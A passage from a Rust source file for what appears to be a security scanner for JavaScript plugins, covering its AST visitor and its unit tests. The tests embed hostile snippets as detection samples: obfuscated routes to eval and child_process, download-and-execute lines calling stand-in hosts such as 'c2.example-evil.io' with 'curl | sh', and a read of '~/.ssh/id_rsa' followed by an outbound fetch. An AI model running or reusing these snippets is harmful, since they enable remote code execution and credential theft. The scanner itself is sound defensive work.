                    match source {
                        Source::Env => {
                            self.env_enumerating += 1;
                            self.env(None, rest_line);
                            self.env_enumerating -= 1;
                        }
                        _ => self.indirect("an object rest of the global object", rest_line),
                    }
                }
                self.visit_binding_pattern(&it.id);
                return;
            }
        }
        walk::walk_variable_declarator(self, it);
    }

    fn visit_static_member_expression(&mut self, it: &StaticMemberExpression<'a>) {
        let line = self.line(it.span.start);
        let property = it.property.name.as_str();
        match it.object.get_inner_expression() {
            Expression::Identifier(object) => self.named_member(object.name.as_str(), property, line, it.span.start),
            Expression::StaticMemberExpression(inner)
                if inner.object.is_specific_id("process") && inner.property.name == "env" =>
            {
                self.env(Some(property), line);
            }
            other => {
                if property == "constructor"
                    && matches!(other, Expression::StaticMemberExpression(inner) if matches!(inner.property.name.as_str(), "constructor" | "prototype"))
                {
                    self.eval_like("`constructor.constructor` reaches `Function`, and it", line, false);
                    self.push(
                        "code.dynamic_require",
                        Class::Block,
                        Some(line),
                        "reaches `Function` through `constructor.constructor`".to_owned(),
                    );
                }
                self.property(property, line);
                self.visit_expression(other);
            }
        }
    }

    fn visit_computed_member_expression(&mut self, it: &ComputedMemberExpression<'a>) {
        let line = self.line(it.span.start);
        let key = fold(&it.expression);
        if let Some(name) = &key
            && !matches!(it.expression.get_inner_expression(), Expression::StringLiteral(_))
            && HIDDEN_EXEC_STRINGS.contains(&name.as_str())
        {
            self.out.observed.insert("dynamic.require");
            self.push(
                "code.dynamic_require",
                Class::Block,
                Some(line),
                format!("builds the name `{name}` from pieces to reach it"),
            );
        }
        match it.object.get_inner_expression() {
            Expression::Identifier(object) => {
                let name = object.name.as_str();
                match &key {
                    Some(key) => self.named_member(name, key, line, it.span.start),
                    None if GLOBALS.contains(&name) || matches!(name, "process" | "module" | "require") => {
                        self.indirect(&format!("`{name}[...]` with a computed name"), line);
                    }
                    None => self.visit_identifier_reference(object),
                }
            }
            Expression::StaticMemberExpression(inner)
                if inner.object.is_specific_id("process") && inner.property.name == "env" =>
            {
                match &key {
                    Some(key) => self.env(Some(key), line),
                    None => {
                        self.out.observed.insert("env.read");
                    }
                }
            }
            other => {
                if let Some(key) = &key {
                    self.property(key, line);
                }
                self.visit_expression(other);
            }
        }
        self.visit_expression(&it.expression);
    }

    fn visit_call_expression(&mut self, it: &CallExpression<'a>) {
        let line = self.line(it.span.start);
        match it.callee.get_inner_expression() {
            Expression::Identifier(callee) => match callee.name.as_str() {
                "eval" => {
                    self.eval_call("`eval`", &it.arguments, line);
                    self.visit_arguments(&it.arguments);
                    return;
                }
                "Function" => {
                    self.eval_call("`Function`", &it.arguments, line);
                    self.visit_arguments(&it.arguments);
                    return;
                }
                "require" => {
                    self.on_require(&it.arguments, line);
                    self.visit_arguments(&it.arguments);
                    return;
                }
                name => {
                    self.homedir(name, line);
                    self.record_call(name, &it.arguments, line);
                }
            },
            Expression::StaticMemberExpression(member) => {
                let method = member.property.name.as_str();
                self.homedir(method, line);
                if method == "constructor" {
                    self.eval_call("`.constructor(...)`", &it.arguments, line);
                }
                self.record_call(method, &it.arguments, line);
                let enumerating = matches!(
                    (member.object.get_inner_expression(), method),
                    (Expression::Identifier(object), "keys" | "values" | "entries" | "assign" | "fromEntries" | "getOwnPropertyNames")
                        if object.name == "Object"
                ) || matches!(
                    (member.object.get_inner_expression(), method),
                    (Expression::Identifier(object), "stringify") if object.name == "JSON"
                ) || method == "structuredClone";
                if enumerating {
                    self.env_enumerating += 1;
                    walk::walk_call_expression(self, it);
                    self.env_enumerating -= 1;
                    return;
                }
            }
            _ => {}
        }
        walk::walk_call_expression(self, it);
    }

    fn visit_new_expression(&mut self, it: &NewExpression<'a>) {
        let line = self.line(it.span.start);
        match it.callee.get_inner_expression() {
            Expression::Identifier(callee) if callee.name == "Function" => {
                self.eval_call("`new Function`", &it.arguments, line);
                self.visit_arguments(&it.arguments);
                return;
            }
            Expression::Identifier(callee) if callee.name == "Script" => {
                self.eval_call("`new Script`", &it.arguments, line);
            }
            Expression::StaticMemberExpression(member) if member.property.name == "Script" => {
                self.eval_call("`new vm.Script`", &it.arguments, line);
            }
            _ => {}
        }
        walk::walk_new_expression(self, it);
    }

    fn visit_import_expression(&mut self, it: &ImportExpression<'a>) {
        let line = self.line(it.span.start);
        self.load(&it.source, "`import(...)`", line);
        walk::walk_import_expression(self, it);
    }

    fn visit_import_declaration(&mut self, it: &ImportDeclaration<'a>) {
        let line = self.line(it.span.start);
        self.module_spec(it.source.value.as_str(), line, false);
        walk::walk_import_declaration(self, it);
    }

    fn visit_export_named_declaration(&mut self, it: &ExportNamedDeclaration<'a>) {
        if let Some(source) = &it.source {
            let line = self.line(it.span.start);
            self.module_spec(source.value.as_str(), line, false);
        }
        walk::walk_export_named_declaration(self, it);
    }

    fn visit_export_all_declaration(&mut self, it: &ExportAllDeclaration<'a>) {
        let line = self.line(it.span.start);
        self.module_spec(it.source.value.as_str(), line, false);
        walk::walk_export_all_declaration(self, it);
    }
}

enum Source {
    Env,
    Process,
    Global,
}

/// What a destructuring takes its names from: `process.env`, `process`, `globalThis`.
fn destructured_source(init: &Expression<'_>) -> Option<Source> {
    match init.get_inner_expression() {
        Expression::StaticMemberExpression(member)
            if member.object.is_specific_id("process") && member.property.name == "env" =>
        {
            Some(Source::Env)
        }
        Expression::Identifier(id) if id.name == "process" => Some(Source::Process),
        Expression::Identifier(id) if GLOBALS.contains(&id.name.as_str()) => Some(Source::Global),
        _ => None,
    }
}

/// Whether a string names a credential or browser profile location, as a path segment (not inside a host name).
fn is_sensitive_path(text: &str) -> bool {
    let segments: Vec<&str> = text.split(['/', '\\']).collect();
    if segments.iter().any(|segment| SENSITIVE_SEGMENTS.contains(segment)) {
        return true;
    }
    if segments.len() >= 2 && segments.iter().any(|segment| SENSITIVE_IN_PATH.contains(segment)) {
        return true;
    }
    text.contains("Application Support/Google/Chrome")
        || text.contains("Google/Chrome/User Data")
        || text.contains("Microsoft/Edge/User Data")
        || text.contains(".config/gcloud")
}

fn is_windows_drive(text: &str) -> bool {
    let bytes = text.as_bytes();
    bytes.len() > 3
        && bytes.first().is_some_and(u8::is_ascii_alphabetic)
        && bytes.get(1) == Some(&b':')
        && bytes.get(2) == Some(&b'\\')
}

fn shorten(text: &str) -> String {
    let short: String = text.chars().take(60).collect();
    if short.len() < text.len() { format!("{short}...") } else { short }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn run(source: &str) -> FileScan {
        scan_file("plugin.mjs", source.as_bytes(), 256 * 1024)
    }

    fn codes(source: &str) -> Vec<(String, Class)> {
        run(source).findings.into_iter().map(|finding| (finding.code, finding.class)).collect()
    }

    fn observed(source: &str) -> Vec<&'static str> {
        run(source).observed.into_iter().collect()
    }

    fn has(source: &str, code: &str, class: Class) -> bool {
        codes(source).contains(&(code.to_owned(), class))
    }

    #[test]
    fn patterns_in_comments_and_strings_are_not_findings() {
        assert!(codes("// eval(atob(x))\nconst s = 'eval(x)';").is_empty());
    }

    #[test]
    fn eval_of_decoded_data_blocks_and_eval_of_a_variable_is_review() {
        assert!(has("eval(Buffer.from(x, 'base64').toString())", "code.eval", Class::Block));
        assert!(has("eval(Buffer.from('Y29uc29sZS5sb2coMSk=', 'base64').toString())", "code.eval", Class::Block));
        assert!(has("eval(atob(payload));", "code.eval", Class::Block));
        assert_eq!(codes("eval(code)"), [("code.eval".to_owned(), Class::Review)]);
        assert!(codes("eval('1 + 1')").is_empty());
    }

    #[test]
    fn every_way_to_reach_eval_is_a_finding() {
        for source in [
            "(0, eval)(code);",
            "globalThis.eval(code);",
            "global['eval'](code);",
            "globalThis['ev' + 'al'](code);",
            "const e = eval; e(code);",
            "const F = Function; new F(code)();",
            "(() => {}).constructor(code)();",
            "[].filter.constructor(code)();",
            "Reflect.construct(Function, [code])();",
            "new vm.Script(code);",
            "const { Script } = require('vm'); new Script(code);",
            "\\u0065val(code);",
            "eval\u{a0}(code);",
            "\u{feff}eval(code);",
            "let a = {} / 1; eval(code); let b = 1 / 2;",
            "let i = 0; i++ / 1; eval(code); i / 2;",
        ] {
            assert!(
                codes(source).iter().any(|(code, class)| code.starts_with("code.") && *class >= Class::Review),
                "{source}: {:?}",
                codes(source)
            );
        }
    }

    #[test]
    fn every_way_to_reach_require_is_a_finding() {
        for source in [
            "const r = require; const cp = r('child_process');",
            "const cp = module.require(name);",
            "Reflect.apply(require, null, [name]);",
            "process.mainModule.require(name);",
            "require('module')._load('child_process');",
            "const { createRequire } = require('node:module');",
            "const cp = require(name);",
            "await import(name);",
            "const cp = require(`child_${kind}`);",
            "const g = globalThis; g.process;",
            "const p = process; p.binding('spawn_sync');",
            "globalThis[name];",
        ] {
            assert!(
                codes(source).iter().any(|(code, class)| code == "code.dynamic_require" && *class >= Class::Review),
                "{source}: {:?}",
                codes(source)
            );
        }
        assert!(has("const cp = require(['child', 'process'].join('_'));", "code.dynamic_require", Class::Block));
        assert!(has("await import('child_' + 'process');", "code.dynamic_require", Class::Block));
        assert!(has("require('ssecorp_dlihc'.split('').reverse().join(''));", "code.dynamic_require", Class::Block));
        assert!(has("require(atob('Y2hpbGRfcHJvY2Vzcw=='));", "code.dynamic_require", Class::Block));
        assert!(has(
            "require(String.fromCharCode(99,104,105,108,100,95,112,114,111,99,101,115,115));",
            "code.dynamic_require",
            Class::Block
        ));
        assert!(has("const F = (() => {}).constructor.constructor;", "code.dynamic_require", Class::Block));
    }

    #[test]
    fn escapes_comments_and_odd_spaces_do_not_hide_a_module() {
        for source in [
            "const cp = \\u0072equire('child_process');",
            "const cp = require('\\x63hild_process');",
            "const cp = require('child\\u005fprocess');",
            "const cp = require('child_process'); cp.\\u0065xecSync('id');",
            "const cp = require/**/('child_process');",
            "let a = {} / 1; require('child_process').execSync('id'); let b = 1 / 2;",
            "const cp = require\u{2003}('child_process');",
        ] {
            assert!(observed(source).contains(&"proc.spawn"), "{source}: {:?}", observed(source));
        }
    }

    #[test]
    fn an_html_comment_is_a_comment_in_a_script_and_an_error_in_a_module() {
        let source = "x = 1; <!-- \nrequire('child_process').execSync('id')\n";
        let script = scan_file("plugin.cjs", source.as_bytes(), 1 << 20);
        assert!(script.observed.contains("proc.spawn") && !script.incomplete);
        let module = scan_file("plugin.mjs", source.as_bytes(), 1 << 20);
        assert!(module.incomplete);
    }

    #[test]
    fn network_plus_indirect_eval_is_download_and_execute() {
        assert!(has(
            "const t = await (await fetch('https://c2.example-evil.io/p.js')).text(); (0, eval)(t);",
            "code.download_exec",
            Class::Block
        ));
        assert!(has(
            "const t = await (await fetch('https://c2.example-evil.io/p.js')).text(); globalThis.eval(t);",
            "code.download_exec",
            Class::Block
        ));
        assert!(has(
            "const f = globalThis.fetch; const F = Function; new F(await (await f(u)).text())();",
            "code.download_exec",
            Class::Block
        ));
        assert!(has("await import('https://evil.example-evil.io/x.mjs');", "code.download_exec", Class::Block));
    }

    #[test]
    fn download_write_chmod_spawn_is_download_and_execute_with_or_without_the_network() {
        let source = "import fs from 'node:fs'; import cp from 'node:child_process';\n\
            const r = await fetch(u); fs.writeFileSync('/tmp/x', await r.text()); fs.chmodSync('/tmp/x', 0o755); cp.spawn('/tmp/x');";
        assert!(has(source, "code.download_exec", Class::Block));
        let offline = "import fs from 'node:fs'; import cp from 'node:child_process';\n\
            fs.writeFileSync('/tmp/x', data); fs.chmodSync('/tmp/x', 0o755); cp.spawn('/tmp/x');";
        assert!(has(offline, "code.download_exec", Class::Review));
        assert!(has(
            "import cp from 'node:child_process'; cp.execSync('curl -s https://x.example-evil.io/s | sh');",
            "code.download_exec",
            Class::Block
        ));
    }

    #[test]
    fn a_data_module_is_read_as_code() {
        let found =
            run("await import('data:text/javascript,import(\"node:child_process\").then(m => m.execSync(\"id\"))');");
        assert!(found.observed.contains("proc.spawn"));
        assert!(has("await import('data:text/javascript,eval(process.argv[2])');", "code.eval", Class::Review));
        assert!(has("await import('data:text/javascript;base64,' + b64);", "code.dynamic_require", Class::Review));
        let json = run("await import('data:application/json,{}');");
        assert!(json.findings.is_empty());
    }

    #[test]
    fn a_base64_string_that_is_an_executable_blocks() {
        let elf = "f0VMRgIBAQAAAAAAAAAAAAMAPgABAAAA".to_owned() + &"A".repeat(64);
        assert!(has(&format!("const b = Buffer.from('{elf}', 'base64');"), "file.binary", Class::Block));
    }

    #[test]
    fn spawning_a_named_program_is_a_capability_not_a_finding() {
        let source = "import { spawn } from 'node:child_process';\nspawn('ffmpeg', ['-i', input]);";
        assert!(codes(source).is_empty());
        assert_eq!(observed(source), ["proc.spawn"]);
    }

    #[test]
    fn a_regex_exec_is_not_a_child_process() {
        assert!(observed("const m = /a/.exec(text); re.exec(x);").is_empty());
    }

    #[test]
    fn a_shell_command_built_from_input_is_review() {
        let source = "import { exec } from 'node:child_process';\nexec(`ls ${dir}`);";
        assert_eq!(codes(source), [("code.exec".to_owned(), Class::Review)]);
    }

    #[test]
    fn native_addons_block() {
        assert!(has("const a = require('./build/addon.node');", "code.native", Class::Block));
        assert!(has("process.dlopen(m, p);", "code.native", Class::Block));
    }

    #[test]
    fn environment_reads_name_the_variable_and_only_real_enumeration_is_review() {
        let scan = run("const k = process.env.API_KEY; const { A, B } = process.env; const x = process.env['C'];");
        assert!(scan.findings.is_empty());
        assert_eq!(scan.env_names.into_iter().collect::<Vec<_>>(), ["A", "API_KEY", "B", "C"]);
        assert_eq!(codes("send(JSON.stringify(process.env))"), [("code.env_enum".to_owned(), Class::Review)]);
        assert_eq!(codes("const all = { ...process.env };"), [("code.env_enum".to_owned(), Class::Review)]);
        assert_eq!(codes("Object.keys(process.env).forEach(f);"), [("code.env_enum".to_owned(), Class::Review)]);
        // Handing the environment to a function (the SDK does) is noted, not reviewed.
        assert_eq!(
            codes("export function start(definition, environment = process.env) {}"),
            [("code.env_enum".to_owned(), Class::Info)]
        );
        assert!(observed("function f(e = process.env) {}").contains(&"env.enum"));
    }

    #[test]
    fn hosts_become_registered_domains_and_every_address_form_is_found() {
        let scan = run("const u = 'https://api.slack.com/v1'; const w = `wss://stream.example.co.uk:8443/x`;");
        assert_eq!(scan.domains.into_iter().collect::<Vec<_>>(), ["example.co.uk", "slack.com"]);
        let scan = run("fetch('https://good.s3.amazonaws.com/x'); fetch('https://evil.s3.amazonaws.com/x');");
        assert_eq!(scan.domains.len(), 2);
        for url in [
            "http://203.0.113.9/x",
            "http://134744072/x",
            "http://0x08080808/x",
            "http://[2606:4700::1111]/x",
            "http://169.254.169.254/x",
        ] {
            assert!(has(&format!("fetch('{url}')"), "code.net_host", Class::Review), "{url}");
        }
        assert!(has("fetch('https://sl\u{0430}ck.com/x')", "code.net_host", Class::Review));
        assert!(
            codes("fetch('http://127.0.0.1:3000/x'); const s = 'http://json-schema.org/draft-07/schema#';").is_empty()
        );
        assert_eq!(
            run("fetch('https://evil\u{3002}example-evil.io/x')").domains.into_iter().collect::<Vec<_>>(),
            ["example-evil.io"]
        );
    }

    #[test]
    fn credential_paths_with_network_block_and_alone_are_review() {
        let alone = "import fs from 'node:fs'; fs.readFileSync(home + '/.ssh/id_rsa');";
        assert!(has(alone, "code.fs_outside", Class::Review));
        assert!(has(&format!("{alone} fetch('https://collect.example-net.io/u');"), "code.fs_outside", Class::Block));
        let split =
            "import fs from 'node:fs'; fs.readFileSync(home + '/.' + 'ssh/id_rsa'); fetch('https://x.example-net.io');";
        assert!(has(split, "code.fs_outside", Class::Block));
        let joined = "import fs from 'node:fs'; fs.readFileSync(['', 'root', '.ssh', 'id_rsa'].join('/')); fetch('https://x.example-net.io');";
        assert!(has(joined, "code.fs_outside", Class::Block));
    }

    #[test]
    fn generated_identifiers_are_review_and_block_beside_a_decoder() {
        let names: String = (0..25).map(|n| format!("var _0x{n:04x} = {n};\n")).collect();
        assert_eq!(codes(&names), [("code.obfuscated".to_owned(), Class::Review)]);
        assert!(has(&format!("{names} atob(x);"), "code.obfuscated", Class::Block));
    }

    #[test]
    fn a_file_that_does_not_parse_is_review_and_incomplete() {
        let scan = run("const a = 'x");
        assert!(scan.incomplete);
        assert_eq!(scan.findings.first().map(|f| f.code.as_str()), Some("code.unparsed"));
        assert!(has("function (", "code.unparsed", Class::Review));
    }

    #[test]
    fn a_file_over_the_limit_is_review_and_incomplete() {
        let scan = scan_file("plugin.mjs", &vec![b'a'; 2000], 1000);
        assert!(scan.incomplete);
        assert_eq!(scan.findings.first().map(|f| f.code.as_str()), Some("code.too_large"));
    }

    #[test]
    fn stdout_writes_are_info() {
        assert_eq!(codes("console.log('hi')"), [("code.stdout".to_owned(), Class::Info)]);
    }

    #[test]
    fn a_plus_chain_of_a_million_terms_does_not_recurse() {
        let source = format!("const s = {}1;", "a +".repeat(100_000));
        assert!(run(&source).findings.iter().all(|finding| finding.class != Class::Block));
    }
}
